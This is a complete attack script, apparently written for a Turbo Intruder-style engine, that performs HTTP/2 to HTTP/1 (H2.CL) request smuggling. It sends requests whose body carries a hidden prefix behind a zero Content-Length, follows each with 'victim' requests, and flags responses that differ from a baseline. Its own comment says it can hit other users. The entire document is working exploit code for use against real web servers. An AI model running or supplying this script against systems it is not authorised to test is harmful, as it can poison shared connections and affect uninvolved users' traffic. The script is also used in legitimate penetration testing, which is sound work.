// H2.CL request smuggling: target.req is a POST with Content-Length: 0 and no body, no %s. Over HTTP/2, 5 rounds of target.req carrying a smuggled prefix (base_input, default GET /robots.txt) as a body its Content-Length hides, then 4 plain copies; keeps responses unlike 3 baseline copies. Can hit other users.
fn queue_requests(target, wordlists) {
    let engine = request_engine(#{ endpoint: target.endpoint, engine: "http2", concurrent_connections: 5, max_retries_per_request: 0 });
    let prefix = if target.base_input == "" { "GET /robots.txt HTTP/1.1\r\nX-Ignore: X" } else { target.base_input };
    if !prefix.contains("\r") { prefix.replace("\n", "\r\n"); }
    engine.set_state("learnt", 0);
    for i in 0..3 { engine.queue(target.req, (), #{ learn: 1, label: "baseline" }); }
    while engine.state("learnt") < 3 { sleep(50); }
    for turn in 0..5 {
        // Content-Length stays 0, so a back-end that trusts it reads the body as the next request.
        engine.queue(target.req + prefix, (), #{ label: "attack", fix_content_length: false });
        for i in 0..4 {
            engine.queue(target.req, (), #{ label: "victim" });
            sleep(50);
        }
        sleep(1000);
    }
}
fn handle_response(req, interesting) {
    if req.label == "baseline" {
        let engine = req.engine;
        engine.set_state("learnt", engine.state("learnt") + 1);
    } else if interesting {
        table.add(req);
    }
}
